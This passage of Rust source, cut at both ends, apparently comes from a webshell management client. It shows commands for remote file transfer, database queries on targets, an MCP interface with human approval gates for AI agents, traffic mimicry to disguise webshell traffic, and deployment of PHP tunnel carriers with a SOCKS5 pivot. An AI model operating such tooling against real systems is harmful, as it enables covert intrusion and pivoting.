                    Ok(Some(checkpoint.written))
                } else {
                    // 远端被改动/删除：从头开始
                    checkpoint.written = 0;
                    Ok(None)
                }
            }
            _ => {
                checkpoints.insert(
                    key,
                    UploadCheckpoint {
                        size,
                        last_modified,
                        written: 0,
                    },
                );
                Ok(None)
            }
        }
    })
    .await
}

/// W4：上传完成，清除检查点（失败时保留，供重试续传）。
#[tauri::command]
pub async fn upload_finish(
    session_id: String,
    remote_path: String,
    app: AppHandle,
) -> Result<(), String> {
    blocking(app, move |state| {
        state
            .upload_checkpoints
            .lock()
            .map_err(|_| "检查点锁异常".to_string())?
            .remove(&(session_id, remote_path));
        Ok(())
    })
    .await
}

/// 拆分远端路径为 `(父目录, 文件名)`，兼容 `/` 与 `\\`；无分隔符返回 `None`。
fn split_parent(path: &str) -> Option<(&str, &str)> {
    let index = path.rfind(['/', '\\'])?;
    let parent = if index == 0 {
        &path[..1]
    } else {
        &path[..index]
    };
    let name = &path[index + 1..];
    if name.is_empty() {
        None
    } else {
        Some((parent, name))
    }
}

/// 取远端文件大小（通过父目录列表）。取不到时返回 `None`（调用方不续传）。
fn remote_file_size(
    state: &AppState,
    ctx: &SessionCtx<'_>,
    session_id: &str,
    remote_path: &str,
) -> Option<u64> {
    let (parent, name) = split_parent(remote_path)?;
    let listing = with_session(state, session_id, |session| {
        ctx.protocol.list_dir(session, parent, &ctx.settings)
    })
    .ok()?;
    listing
        .entries
        .into_iter()
        .find(|entry| entry.name == name && !entry.is_dir)
        .map(|entry| entry.size)
}

/// 分块读取远端文件（`length = 0` 表示读到文件尾）。
///
/// 与 `write_chunk` 对称：MCP 的 `fs_read` 用它做偏移读取，避免把整个文件
/// 读进上下文；前端后续做分块预览也可复用。
///
/// 只对**失败**写审计：成功读取由调用方（MCP 工具层）统一记 `mcp.<tool>`，
/// 否则 agent 轮询读会瞬间冲垮审计表。
#[tauri::command]
pub async fn read_chunk(
    session_id: String,
    path: String,
    offset: u64,
    length: u64,
    app: AppHandle,
) -> Result<FileChunk, String> {
    blocking(app, move |state| {
        let ctx = session_ctx(state, &session_id)?;
        acquire_token(state, &session_id, 1.0, std::time::Duration::from_secs(2))?;
        let data = with_session(state, &session_id, |session| {
            ctx.protocol
                .read_chunk(session, &path, offset, length, &ctx.settings)
        })
        .inspect_err(|error| {
            audit(
                state,
                &ctx.workspace_id,
                Some(&ctx.shell.id),
                "file.read",
                "error",
                error,
            )
        })?;
        let size = data.len() as u64;
        Ok(FileChunk {
            data_b64: base64::engine::general_purpose::STANDARD.encode(&data),
            offset,
            size,
            // length = 0 表示"一直读到文件尾"，本次已读完；否则不足请求长度即到尾
            eof: length == 0 || size < length,
        })
    })
    .await
}

#[tauri::command]
pub async fn download_file(
    session_id: String,
    remote_path: String,
    local_path: String,
    app: AppHandle,
) -> Result<TransferOutcome, String> {
    blocking(app, move |state| {
        let ctx = session_ctx(state, &session_id)?;
        // S4：下载目标必须是用户选定（save 对话框）的普通路径，拒绝敏感目录
        let safe = sanitize_local_path(state, &local_path, true)?;
        // W4：先写 `<目标>.dswpart`，完成后原子改名 —— 中断重试时可从断点续传
        let part_path = std::path::PathBuf::from(format!("{}.dswpart", safe.display()));
        let key = (
            session_id.clone(),
            remote_path.clone(),
            safe.display().to_string(),
        );
        let chunk_size = ctx.settings.chunk_size_mb.max(1) * 1024 * 1024;

        // 续传判定：远端大小与检查点一致、且本地临时文件长度等于检查点偏移
        let remote_size = remote_file_size(state, &ctx, &session_id, &remote_path);
        let resumed_from = {
            let part_len = std::fs::metadata(&part_path).ok().map(|meta| meta.len());
            let mut checkpoints = state
                .download_checkpoints
                .lock()
                .map_err(|_| "检查点锁异常".to_string())?;
            let resume = checkpoints
                .get(&key)
                .and_then(|checkpoint| match remote_size {
                    Some(size)
                        if checkpoint.written > 0
                            && checkpoint.remote_size == size
                            && part_len == Some(checkpoint.written)
                            && checkpoint.written < size =>
                    {
                        Some(checkpoint.written)
                    }
                    _ => None,
                });
            let from = resume.unwrap_or(0);
            checkpoints.insert(
                key.clone(),
                DownloadCheckpoint {
                    remote_size: remote_size.unwrap_or(0),
                    written: from,
                },
            );
            from
        };

        let mut written = resumed_from;
        let mut file = std::fs::OpenOptions::new()
            .create(true)
            .write(true)
            .append(written > 0)
            .truncate(written == 0)
            .open(&part_path)
            .map_err(|error| format!("创建本地临时文件失败：{error}"))?;
        if resumed_from > 0 {
            audit(
                state,
                &ctx.workspace_id,
                Some(&ctx.shell.id),
                "file.download",
                "success",
                &format!("续传下载：{remote_path} 自 {resumed_from} 字节处继续"),
            );
        }
        loop {
            acquire_token(state, &session_id, 1.0, std::time::Duration::from_secs(2))?;
            let chunk = with_session(state, &session_id, |session| {
                ctx.protocol
                    .read_chunk(session, &remote_path, written, chunk_size, &ctx.settings)
            })
            .inspect_err(|error| {
                audit(
                    state,
                    &ctx.workspace_id,
                    Some(&ctx.shell.id),
                    "file.download",
                    "error",
                    error,
                )
            })?;
            if chunk.is_empty() {
                break;
            }
            // 护栏：返回块大于请求长度说明目标忽略了偏移（旧版 stub），
            // 此时"短块 = EOF"永不成立 → 会无限追加写满本地磁盘，必须立即中止。
            if chunk.len() as u64 > chunk_size {
                return Err(format!(
                    "下载中止：目标返回 {} 字节，超过单块请求长度 {chunk_size} 字节；\
                     可能是目标 stub 不支持偏移读取，请重新生成并上传 stub",
                    chunk.len()
                ));
            }
            file.write_all(&chunk)
                .map_err(|error| format!("写入本地临时文件失败：{error}"))?;
            written += chunk.len() as u64;
            // 每块更新检查点（进程内；应用重启后检查点失效，但 .dswpart 会从头覆盖）
            if let Ok(mut checkpoints) = state.download_checkpoints.lock()
                && let Some(checkpoint) = checkpoints.get_mut(&key)
            {
                checkpoint.written = written;
            }
            if (chunk.len() as u64) < chunk_size {
                break;
            }
        }
        file.flush()
            .map_err(|error| format!("刷新本地文件失败：{error}"))?;
        drop(file);
        // 完成后替换目标文件（Windows 上 rename 不能覆盖已有文件）
        let _ = std::fs::remove_file(&safe);
        std::fs::rename(&part_path, &safe).map_err(|error| format!("替换目标文件失败：{error}"))?;
        if let Ok(mut checkpoints) = state.download_checkpoints.lock() {
            checkpoints.remove(&key);
        }
        let resume_note = if resumed_from > 0 {
            format!("，自 {resumed_from} 字节续传")
        } else {
            String::new()
        };
        audit(
            state,
            &ctx.workspace_id,
            Some(&ctx.shell.id),
            "file.download",
            "success",
            &format!("下载文件：{remote_path} → {local_path}（{written} 字节{resume_note}）"),
        );
        Ok(TransferOutcome {
            bytes: written,
            resumed_from,
        })
    })
    .await
}

#[tauri::command]
pub async fn delete_path(session_id: String, path: String, app: AppHandle) -> Result<(), String> {
    delete_path_with_caller(policy::Caller::Human, session_id, path, app).await
}

/// 带调用方身份的实现（MCP 传 [`policy::Caller::Mcp`]）。
pub async fn delete_path_with_caller(
    caller: policy::Caller,
    session_id: String,
    path: String,
    app: AppHandle,
) -> Result<(), String> {
    blocking(app, move |state| {
        let ctx = session_ctx(state, &session_id)?;
        policy::run(
            state,
            session_gate(
                "fs.delete",
                caller,
                &ctx,
                serde_json::json!({ "path": path }),
            ),
            || {
                with_session(state, &session_id, |session| {
                    ctx.protocol.delete_path(session, &path, &ctx.settings)
                })
                .inspect_err(|error| {
                    audit(
                        state,
                        &ctx.workspace_id,
                        Some(&ctx.shell.id),
                        "file.delete",
                        "error",
                        error,
                    )
                })?;
                audit(
                    state,
                    &ctx.workspace_id,
                    Some(&ctx.shell.id),
                    "file.delete",
                    "success",
                    &format!("删除：{path}"),
                );
                invalidate_dir_cache(state, &session_id);
                Ok(())
            },
        )
    })
    .await
}

#[tauri::command]
pub async fn rename_path(
    session_id: String,
    from: String,
    to: String,
    app: AppHandle,
) -> Result<(), String> {
    rename_path_with_caller(policy::Caller::Human, session_id, from, to, app).await
}

pub async fn rename_path_with_caller(
    caller: policy::Caller,
    session_id: String,
    from: String,
    to: String,
    app: AppHandle,
) -> Result<(), String> {
    blocking(app, move |state| {
        let ctx = session_ctx(state, &session_id)?;
        policy::run(
            state,
            session_gate(
                "fs.rename",
                caller,
                &ctx,
                serde_json::json!({ "from": from, "to": to }),
            ),
            || {
                with_session(state, &session_id, |session| {
                    ctx.protocol.rename_path(session, &from, &to, &ctx.settings)
                })
                .inspect_err(|error| {
                    audit(
                        state,
                        &ctx.workspace_id,
                        Some(&ctx.shell.id),
                        "file.rename",
                        "error",
                        error,
                    )
                })?;
                audit(
                    state,
                    &ctx.workspace_id,
                    Some(&ctx.shell.id),
                    "file.rename",
                    "success",
                    &format!("重命名：{from} → {to}"),
                );
                invalidate_dir_cache(state, &session_id);
                Ok(())
            },
        )
    })
    .await
}

#[tauri::command]
pub async fn touch_path(
    session_id: String,
    path: String,
    timestamp: u64,
    app: AppHandle,
) -> Result<(), String> {
    touch_path_with_caller(policy::Caller::Human, session_id, path, timestamp, app).await
}

pub async fn touch_path_with_caller(
    caller: policy::Caller,
    session_id: String,
    path: String,
    timestamp: u64,
    app: AppHandle,
) -> Result<(), String> {
    blocking(app, move |state| {
        let ctx = session_ctx(state, &session_id)?;
        policy::run(
            state,
            session_gate(
                "fs.touch",
                caller,
                &ctx,
                serde_json::json!({ "path": path, "timestamp": timestamp }),
            ),
            || {
                with_session(state, &session_id, |session| {
                    ctx.protocol
                        .touch_path(session, &path, timestamp, &ctx.settings)
                })
                .inspect_err(|error| {
                    audit(
                        state,
                        &ctx.workspace_id,
                        Some(&ctx.shell.id),
                        "file.touch",
                        "error",
                        error,
                    )
                })?;
                audit(
                    state,
                    &ctx.workspace_id,
                    Some(&ctx.shell.id),
                    "file.touch",
                    "success",
                    &format!("touch：{path}"),
                );
                invalidate_dir_cache(state, &session_id);
                Ok(())
            },
        )
    })
    .await
}

#[tauri::command]
pub async fn create_dir(session_id: String, path: String, app: AppHandle) -> Result<(), String> {
    create_dir_with_caller(policy::Caller::Human, session_id, path, app).await
}

pub async fn create_dir_with_caller(
    caller: policy::Caller,
    session_id: String,
    path: String,
    app: AppHandle,
) -> Result<(), String> {
    blocking(app, move |state| {
        let ctx = session_ctx(state, &session_id)?;
        policy::run(
            state,
            session_gate(
                "fs.mkdir",
                caller,
                &ctx,
                serde_json::json!({ "path": path }),
            ),
            || {
                with_session(state, &session_id, |session| {
                    ctx.protocol.create_dir(session, &path, &ctx.settings)
                })
                .inspect_err(|error| {
                    audit(
                        state,
                        &ctx.workspace_id,
                        Some(&ctx.shell.id),
                        "file.mkdir",
                        "error",
                        error,
                    )
                })?;
                audit(
                    state,
                    &ctx.workspace_id,
                    Some(&ctx.shell.id),
                    "file.mkdir",
                    "success",
                    &format!("新建目录：{path}"),
                );
                invalidate_dir_cache(state, &session_id);
                Ok(())
            },
        )
    })
    .await
}

// --- 数据库管理 ---

#[tauri::command]
pub async fn list_request_log(
    endpoint: Option<String>,
    app: AppHandle,
) -> Result<Vec<RequestRecord>, String> {
    blocking(app, move |_state| {
        Ok(crate::protocol::reqlog::list_requests(
            endpoint.as_deref(),
            None,
        ))
    })
    .await
}

#[tauri::command]
pub async fn clear_request_log(app: AppHandle) -> Result<(), String> {
    blocking(app, move |_state| {
        crate::protocol::reqlog::clear_requests();
        Ok(())
    })
    .await
}

#[tauri::command]
pub async fn db_probe(
    session_id: String,
    connection: DbConnection,
    app: AppHandle,
) -> Result<DbProbeResult, String> {
    blocking(app, move |state| {
        let ctx = session_ctx(state, &session_id)?;
        let result = with_session(state, &session_id, |session| {
            ctx.protocol.db_probe(session, &connection, &ctx.settings)
        })
        .inspect_err(|error| {
            audit(
                state,
                &ctx.workspace_id,
                Some(&ctx.shell.id),
                "db.probe",
                "error",
                error,
            )
        })?;
        audit(
            state,
            &ctx.workspace_id,
            Some(&ctx.shell.id),
            "db.probe",
            "success",
            &format!(
                "探测数据库：{}@{}（{} 个库）",
                connection.driver,
                connection.host.as_deref().unwrap_or("localhost"),
                result.databases.len()
            ),
        );
        Ok(result)
    })
    .await
}

#[tauri::command]
pub async fn db_query(
    session_id: String,
    connection: DbConnection,
    sql: String,
    app: AppHandle,
) -> Result<DbQueryResult, String> {
    db_query_with_caller(policy::Caller::Human, session_id, connection, sql, app).await
}

pub async fn db_query_with_caller(
    caller: policy::Caller,
    session_id: String,
    connection: DbConnection,
    sql: String,
    app: AppHandle,
) -> Result<DbQueryResult, String> {
    blocking(app, move |state| {
        let ctx = session_ctx(state, &session_id)?;
        policy::run(
            state,
            session_gate(
                "db.query",
                caller,
                &ctx,
                serde_json::json!({
                    "driver": connection.driver,
                    "host": connection.host,
                    "sql": sql,
                }),
            ),
            || {
                let result = with_session(state, &session_id, |session| {
                    ctx.protocol
                        .db_query(session, &connection, &sql, &ctx.settings)
                })
                .inspect_err(|error| {
                    audit(
                        state,
                        &ctx.workspace_id,
                        Some(&ctx.shell.id),
                        "db.query",
                        "error",
                        error,
                    )
                })?;
                let sql_preview: String = sql.chars().take(120).collect();
                audit(
                    state,
                    &ctx.workspace_id,
                    Some(&ctx.shell.id),
                    "db.query",
                    "success",
                    &format!("数据库查询（{}）：{}", connection.driver, sql_preview),
                );
                Ok(result)
            },
        )
    })
    .await
}

// ---------------------------------------------------------------------------
// MCP 服务端控制（cargo feature `mcp`）。
//
// 这些命令在关闭 feature 时仍保留定义：前端调用面保持稳定，仅返回明确错误，
// 避免出现「前端有调用、后端无此命令」的契约缺口。
// ---------------------------------------------------------------------------

/// 读取 MCP 设置（若令牌为空则生成一个并落库：启用前必须先有令牌）。
///
/// 注意：`audit()` 内部会再取一次数据库锁，因此此处**不能**在持有 guard 时调用，
/// 否则 std::sync::Mutex 非重入会直接死锁。
#[cfg(feature = "mcp")]
fn ensure_mcp_settings(state: &AppState) -> Result<AppSettings, String> {
    let mut settings = {
        let database = state
            .database
            .lock()
            .map_err(|_| "数据库锁异常".to_string())?;
        database.get_settings().map_err(|error| error.to_string())?
    };
    if settings.mcp_token.trim().is_empty() {
        settings.mcp_token = crate::mcp::generate_token();
        {
            let database = state
                .database
                .lock()
                .map_err(|_| "数据库锁异常".to_string())?;
            database
                .update_settings(&settings)
                .map_err(|error| error.to_string())?;
        }
        audit(
            state,
            "system",
            None,
            "mcp.token",
            "success",
            "首次启用 MCP：已生成访问令牌",
        );
    }
    Ok(settings)
}

#[tauri::command]
pub async fn mcp_status(app: AppHandle) -> Result<dosword_sdk::domain::McpStatus, String> {
    #[cfg(feature = "mcp")]
    {
        Ok(app.state::<crate::mcp::McpState>().status())
    }
    #[cfg(not(feature = "mcp"))]
    {
        let _ = app;
        Err("本构建未启用 MCP 支持（cargo feature `mcp`）".to_string())
    }
}

#[tauri::command]
pub async fn mcp_start(app: AppHandle) -> Result<dosword_sdk::domain::McpStatus, String> {
    #[cfg(feature = "mcp")]
    {
        // 令牌与端口：锁作用域内读取，避免跨 await 持有数据库锁
        let settings = {
            let state = app.state::<AppState>();
            let mut settings = ensure_mcp_settings(&state)?;
            settings.mcp_enabled = true;
            state
                .database
                .lock()
                .map_err(|_| "数据库锁异常".to_string())?
                .update_settings(&settings)
                .map_err(|error| error.to_string())?;
            audit(
                &state,
                "system",
                None,
                "mcp.start",
                "success",
                &format!("启动 MCP 服务：127.0.0.1:{}", settings.mcp_port),
            );
            settings
        };

        let state = app.state::<crate::mcp::McpState>();
        state.start(app.clone(), &settings).await?;
        Ok(state.status())
    }
    #[cfg(not(feature = "mcp"))]
    {
        let _ = app;
        Err("本构建未启用 MCP 支持（cargo feature `mcp`）".to_string())
    }
}

#[tauri::command]
pub async fn mcp_stop(app: AppHandle) -> Result<dosword_sdk::domain::McpStatus, String> {
    #[cfg(feature = "mcp")]
    {
        {
            let state = app.state::<AppState>();
            let mut settings = ensure_mcp_settings(&state)?;
            settings.mcp_enabled = false;
            state
                .database
                .lock()
                .map_err(|_| "数据库锁异常".to_string())?
                .update_settings(&settings)
                .map_err(|error| error.to_string())?;
            audit(
                &state,
                "system",
                None,
                "mcp.stop",
                "success",
                "停止 MCP 服务",
            );
        }
        let state = app.state::<crate::mcp::McpState>();
        state.stop();
        Ok(state.status())
    }
    #[cfg(not(feature = "mcp"))]
    {
        let _ = app;
        Err("本构建未启用 MCP 支持（cargo feature `mcp`）".to_string())
    }
}

/// 轮换访问令牌并返回新令牌（服务运行中会以新令牌重启）。
#[tauri::command]
pub async fn mcp_rotate_token(app: AppHandle) -> Result<String, String> {
    #[cfg(feature = "mcp")]
    {
        let (settings, running) = {
            let state = app.state::<AppState>();
            let mut settings = ensure_mcp_settings(&state)?;
            settings.mcp_token = crate::mcp::generate_token();
            state
                .database
                .lock()
                .map_err(|_| "数据库锁异常".to_string())?
                .update_settings(&settings)
                .map_err(|error| error.to_string())?;
            audit(
                &state,
                "system",
                None,
                "mcp.token",
                "override",
                "轮换 MCP 访问令牌（旧令牌立即失效）",
            );
            let running = app.state::<crate::mcp::McpState>().is_running();
            (settings, running)
        };

        if running {
            let state = app.state::<crate::mcp::McpState>();
            state.start(app.clone(), &settings).await?;
        }
        Ok(settings.mcp_token)
    }
    #[cfg(not(feature = "mcp"))]
    {
        let _ = app;
        Err("本构建未启用 MCP 支持（cargo feature `mcp`）".to_string())
    }
}

#[tauri::command]
pub async fn mcp_recent_calls(
    limit: Option<u32>,
    app: AppHandle,
) -> Result<Vec<dosword_sdk::domain::McpCallRecord>, String> {
    #[cfg(feature = "mcp")]
    {
        let limit = limit.unwrap_or(50).clamp(1, 200) as usize;
        Ok(app.state::<crate::mcp::McpState>().recent(limit))
    }
    #[cfg(not(feature = "mcp"))]
    {
        let _ = (limit, app);
        Err("本构建未启用 MCP 支持（cargo feature `mcp`）".to_string())
    }
}

#[tauri::command]
pub async fn mcp_clear_log(app: AppHandle) -> Result<(), String> {
    #[cfg(feature = "mcp")]
    {
        app.state::<crate::mcp::McpState>().clear_log();
        Ok(())
    }
    #[cfg(not(feature = "mcp"))]
    {
        let _ = app;
        Err("本构建未启用 MCP 支持（cargo feature `mcp`）".to_string())
    }
}

/// 待人工确认的执行级 / 策略审批操作（与策略网关共用同一队列）。
#[tauri::command]
pub async fn mcp_pending_approvals(
    app: AppHandle,
) -> Result<Vec<dosword_sdk::domain::McpPendingApproval>, String> {
    let state = app.state::<AppState>();
    Ok(state
        .policy
        .pending_approvals()
        .into_iter()
        .map(|item| dosword_sdk::domain::McpPendingApproval {
            id: item.id,
            tool: item.op,
            summary: item.summary,
            requested_at: item.requested_at,
        })
        .collect())
}

/// 批准或拒绝一个执行级操作。批准后 120 秒内、参数完全一致的重试才会生效（一次性）。
#[tauri::command]
pub async fn mcp_resolve_approval(
    id: String,
    approve: bool,
    app: AppHandle,
) -> Result<dosword_sdk::domain::McpPendingApproval, String> {
    let state = app.state::<AppState>();
    let (record, approved) = state.policy.resolve_approval(&id, approve)?;
    audit(
        &state,
        "system",
        None,
        "mcp.approval",
        if approved { "success" } else { "denied" },
        &format!(
            "执行级/策略操作{}：{}｜{}",
            if approved { "已批准" } else { "已拒绝" },
            record.op,
            record.summary
        ),
    );
    Ok(dosword_sdk::domain::McpPendingApproval {
        id: record.id,
        tool: record.op,
        summary: record.summary,
        requested_at: record.requested_at,
    })
}

// ---------------------------------------------------------------------------
// P7 目标知识图谱与模型上下文投影
// ---------------------------------------------------------------------------

/// 写入 / 更新事实节点（必须带来源；不能覆盖假设节点）。
#[tauri::command]
pub async fn kg_upsert_fact(
    input: crate::kg::FactInput,
    app: AppHandle,
) -> Result<crate::kg::KgNode, String> {
    blocking(app, move |state| crate::kg::upsert_fact(state, &input)).await
}

/// 写入假设节点（始终 unverified，不能直接当事实用）。
#[tauri::command]
pub async fn kg_add_hypothesis(
    input: crate::kg::HypothesisInput,
    app: AppHandle,
) -> Result<crate::kg::KgNode, String> {
    blocking(app, move |state| crate::kg::add_hypothesis(state, &input)).await
}

/// 显式晋升假设为 verified 事实（必须携带新的验证证据）。
#[tauri::command]
pub async fn kg_promote_hypothesis(
    hypothesis_id: String,
    verification: serde_json::Value,
    app: AppHandle,
) -> Result<crate::kg::KgNode, String> {
    blocking(app, move |state| {
        crate::kg::promote_hypothesis(state, &hypothesis_id, &verification)
    })
    .await
}

/// 显式拒绝假设（必须填写理由；拒绝后不可晋升、不进入模型上下文）。
#[tauri::command]
pub async fn kg_reject_hypothesis(
    hypothesis_id: String,
    reason: String,
    app: AppHandle,
) -> Result<crate::kg::KgNode, String> {
    blocking(app, move |state| {
        crate::kg::reject_hypothesis(state, &hypothesis_id, &reason)
    })
    .await
}

/// 以某节点为起点的 k-hop 子图（深度 1–4，最多 200 节点）。
#[tauri::command]
pub async fn kg_subgraph(
    node_id: String,
    max_depth: Option<u32>,
    app: AppHandle,
) -> Result<crate::kg::KgGraph, String> {
    blocking(app, move |state| {
        crate::kg::subgraph_from(state, &node_id, max_depth.unwrap_or(2))
    })
    .await
}

/// 子图查询（可按节点类型 / 轨道 / 实例 / 状态 / 文本过滤）。
#[tauri::command]
pub async fn kg_query(
    query: crate::kg::KgQuery,
    app: AppHandle,
) -> Result<crate::kg::KgGraph, String> {
    blocking(app, move |state| crate::kg::query_graph(state, &query)).await
}

/// 批准不可信节点进入模型上下文（显式审批动作）。
#[tauri::command]
pub async fn kg_approve_node(node_id: String, app: AppHandle) -> Result<crate::kg::KgNode, String> {
    blocking(app, move |state| {
        crate::kg::approve_node_for_context(state, &node_id)
    })
    .await
}

/// 图谱统计。
#[tauri::command]
pub async fn kg_stats(app: AppHandle) -> Result<crate::kg::KgStats, String> {
    blocking(app, crate::kg::graph_stats).await
}

/// 写入关系边（两端节点必须存在）。
#[tauri::command]
pub async fn kg_upsert_edge(
    src_id: String,
    edge_type: String,
    dst_id: String,
    evidence: serde_json::Value,
    app: AppHandle,
) -> Result<crate::kg::KgEdge, String> {
    blocking(app, move |state| {
        crate::kg::upsert_edge(state, &src_id, &edge_type, &dst_id, &evidence)
    })
    .await
}

/// 构造模型上下文：确定性事实 + 未核验假设；不可信原始回显默认扣留。
#[tauri::command]
pub async fn kg_model_context(
    query: crate::kg::KgQuery,
    app: AppHandle,
) -> Result<crate::kg::ModelContext, String> {
    blocking(app, move |state| {
        crate::kg::build_model_context(state, &query)
    })
    .await
}

// ---------------------------------------------------------------------------
// P4 信道拟态：流量画像导入 / 查询 / 节拍分片计划 / 指纹能力报告
// ---------------------------------------------------------------------------

#[tauri::command]
pub async fn mimicry_import_har(
    shell_id: String,
    content: String,
    app: AppHandle,
) -> Result<crate::mimicry::TrafficProfileView, String> {
    blocking(app, move |state| {
        Ok(crate::mimicry::import_har(state, &shell_id, &content)?.view())
    })
    .await
}

#[tauri::command]
pub async fn mimicry_import_openapi(
    shell_id: String,
    content: String,
    app: AppHandle,
) -> Result<crate::mimicry::TrafficProfileView, String> {
    blocking(app, move |state| {
        Ok(crate::mimicry::import_openapi(state, &shell_id, &content)?.view())
    })
    .await
}

#[tauri::command]
pub async fn mimicry_get(
    shell_id: String,
    app: AppHandle,
) -> Result<Option<serde_json::Value>, String> {
    blocking(app, move |state| {
        let stored = crate::mimicry::get_profile(state, &shell_id)?;
        Ok(stored.map(|item| serde_json::to_value(item.view()).unwrap_or(serde_json::Value::Null)))
    })
    .await
}

#[tauri::command]
pub async fn mimicry_list(app: AppHandle) -> Result<serde_json::Value, String> {
    blocking(app, move |state| {
        let profiles = crate::mimicry::list_profiles(state)?;
        let views: Vec<crate::mimicry::TrafficProfileView> =
            profiles.iter().map(|item| item.view()).collect();
        serde_json::to_value(views).map_err(|error| error.to_string())
    })
    .await
}

#[tauri::command]
pub async fn mimicry_remove(shell_id: String, app: AppHandle) -> Result<(), String> {
    blocking(app, move |state| {
        crate::mimicry::remove_profile(state, &shell_id)
    })
    .await
}

/// 按已导入的流量画像生成一次发送计划（抖动延迟 / 加权路由 / 自适应分片）。
#[tauri::command]
pub async fn mimicry_plan(
    shell_id: String,
    body_size: Option<u64>,
    seed: Option<u64>,
    app: AppHandle,
) -> Result<serde_json::Value, String> {
    blocking(app, move |state| {
        let stored = crate::mimicry::get_profile(state, &shell_id)?
            .ok_or_else(|| format!("该 Shell 尚未导入流量画像：{shell_id}"))?;
        let config = crate::mimicry::shape::ShapeConfig::for_profile(
            &stored.profile,
            seed.unwrap_or(0x5EED),
        );
        let plan = crate::mimicry::shape::plan_for_profile(
            &stored.profile,
            body_size.unwrap_or(0),
            &config,
        );
        Ok(serde_json::json!({
            "shellId": shell_id,
            "profileHash": stored.profile_hash,
            "jitterMode": config.jitter_mode,
            "jitterMinMs": config.jitter_min_ms,
            "jitterMaxMs": config.jitter_max_ms,
            "plan": plan,
        }))
    })
    .await
}

/// 当前传输栈的指纹能力报告（P4 spike 结论与候选栈）。
#[tauri::command]
pub fn mimicry_fingerprint_status() -> serde_json::Value {
    serde_json::to_value(crate::mimicry::fingerprint::status()).unwrap_or(serde_json::Value::Null)
}

// ---------------------------------------------------------------------------
// P5 独立隧道：载体能力探测与传输模式降级决策
// ---------------------------------------------------------------------------

/// 根据载体探测结果选择传输模式（全双工 / 半双工分块 / 双信道 / 短轮询）。
#[tauri::command]
pub fn tunnel_select_carrier(
    probe: crate::tunnel::carrier::CarrierProbe,
) -> crate::tunnel::carrier::CarrierDecision {
    crate::tunnel::negotiate_carrier(&probe)
}

/// 打开隧道并登记到活跃隧道注册表（TTL 到期自动回收并写 `tunnel.close`）。
///
/// 若 `request.session_id` 非空：在该会话对应目标上部署 PHP 隧道端点（真实
/// WebShell 载体），完成探活/流式探测（`CarrierProbe` → `select_carrier`）后再登记；
/// 载体部署或探测失败会关闭刚建立的隧道并返回错误。
fn open_tunnel_with_carrier_sync(
    state: &AppState,
    request: &crate::tunnel::TunnelOpenRequest,
) -> Result<crate::tunnel::TunnelSummary, String> {
    if request.mesh_relay.unwrap_or(false) {
        let gate = policy::GateRequest::new(
            "tunnel.mesh_relay",
            policy::Caller::Human,
            serde_json::json!({
                "peer": request.peer,
                "session_id": request.session_id,
                "mesh_relay": true,
            }),
        );
        policy::run(state, gate, || Ok::<(), String>(()))?;
    }
    let _ = crate::tunnel::purge_expired_tunnels(state, std::time::Instant::now())?;
    let session = crate::tunnel::open_tunnel(state, request)?;
    let carrier = match request
        .session_id
        .as_deref()
        .map(str::trim)
        .filter(|value| !value.is_empty())
    {
        Some(session_id) => {
            let deployed = (|| -> Result<crate::tunnel::webshell::DeployedCarrier, String> {
                let ctx = session_ctx(state, session_id)?;
                let (session_state, current_dir) = {
                    let mut sessions = state
                        .sessions
                        .lock()
                        .map_err(|_| "会话锁异常".to_string())?;
                    let active = sessions.get_mut(session_id)?;
                    (active.state.clone(), active.info.current_dir.clone())
                };
                crate::tunnel::webshell::deploy_tunnel_carrier(
                    ctx.protocol,
                    session_state.as_ref(),
                    &ctx.settings,
                    &ctx.shell.endpoint,
                    request.remote_dir.as_deref(),
                    Some(current_dir.as_str()),
                    Some(session_id),
                )
            })();
            match deployed {
                Ok(carrier) => {
                    if let Some(ms) = request.carrier_rollover_ms {
                        carrier.client.set_rollover_interval_ms(ms);
                    }
                    carrier
                        .client
                        .set_mesh_relay_enabled(request.mesh_relay.unwrap_or(false));
                    carrier
                        .client
                        .set_auto_rebind_enabled(request.auto_rebind.unwrap_or(false));
                    Some(carrier)
                }
                Err(error) => {
                    let _ = session.close(state);
                    return Err(format!("隧道载体部署失败，已关闭隧道：{error}"));
                }
            }
        }
        None => None,
    };
    crate::tunnel::registry_register(state, session, carrier)
}

#[tauri::command]
pub async fn tunnel_open(
    request: crate::tunnel::TunnelOpenRequest,
    app: AppHandle,
) -> Result<crate::tunnel::TunnelSummary, String> {
    blocking(app, move |state| {
        open_tunnel_with_carrier_sync(state, &request)
    })
    .await
}

/// 列出活跃隧道（顺带回收 TTL 到期会话）。
#[tauri::command]
pub async fn tunnel_list(app: AppHandle) -> Result<Vec<crate::tunnel::TunnelSummary>, String> {
    blocking(app, crate::tunnel::registry_list).await
}

/// 载体健康检查：实时 ping 延迟、当前传输模式、WebSocket 存活、LB 亲和与轮换/失败统计。
#[tauri::command]
pub async fn tunnel_carrier_health(
    tunnel_id: String,
    app: AppHandle,
) -> Result<serde_json::Value, String> {
    blocking(app, move |state| {
        let client = crate::tunnel::carrier_client(state, &tunnel_id)?
            .ok_or_else(|| format!("隧道 {tunnel_id} 未部署 WebShell 载体"))?;
        serde_json::to_value(client.health_check())
            .map_err(|error| format!("序列化载体健康状态失败：{error}"))
    })
    .await
}

/// 载体重绑新实例：清空旧 LB 亲和 / 身份 pin / 失联诊断、关闭旧 WS 会话并重置游标，
/// 对当前端点重新探测与模式协商（会重置载体现有状态）。
#[tauri::command]
pub async fn tunnel_carrier_rebind(
    tunnel_id: String,
    app: AppHandle,
) -> Result<serde_json::Value, String> {
    blocking(app, move |state| {
        let gate = policy::GateRequest::new(
            "tunnel.carrier_rebind",
            policy::Caller::Human,
            serde_json::json!({
                "tunnel_id": tunnel_id,
            }),
        );
        policy::run(state, gate, || {
            let client = crate::tunnel::carrier_client(state, &tunnel_id)?
                .ok_or_else(|| format!("隧道 {tunnel_id} 未部署 WebShell 载体"))?;
            let report = client.rebind()?;
            serde_json::to_value(report).map_err(|error| format!("序列化载体重绑结果失败：{error}"))
        })
    })
    .await
}

/// 关闭指定隧道并写 `tunnel.close` 账本。
#[tauri::command]
pub async fn tunnel_close(
    tunnel_id: String,
    app: AppHandle,
) -> Result<crate::tunnel::TunnelStats, String> {
    blocking(app, move |state| {
        crate::tunnel::registry_close(state, &tunnel_id)
    })
    .await
}

/// 启动绑定到某条隧道的本地 SOCKS5 入口（仅回环地址）。
/// 目标先经确定性拦截（云元数据 / 链路本地）与可选 CIDR 白/黑名单，再建立逻辑流。
#[allow(clippy::too_many_arguments)] // Tauri IPC 参数是扁平命名参数，无法收进结构体
#[tauri::command]
pub async fn tunnel_socks_start(
    tunnel_id: String,
    bind: Option<String>,
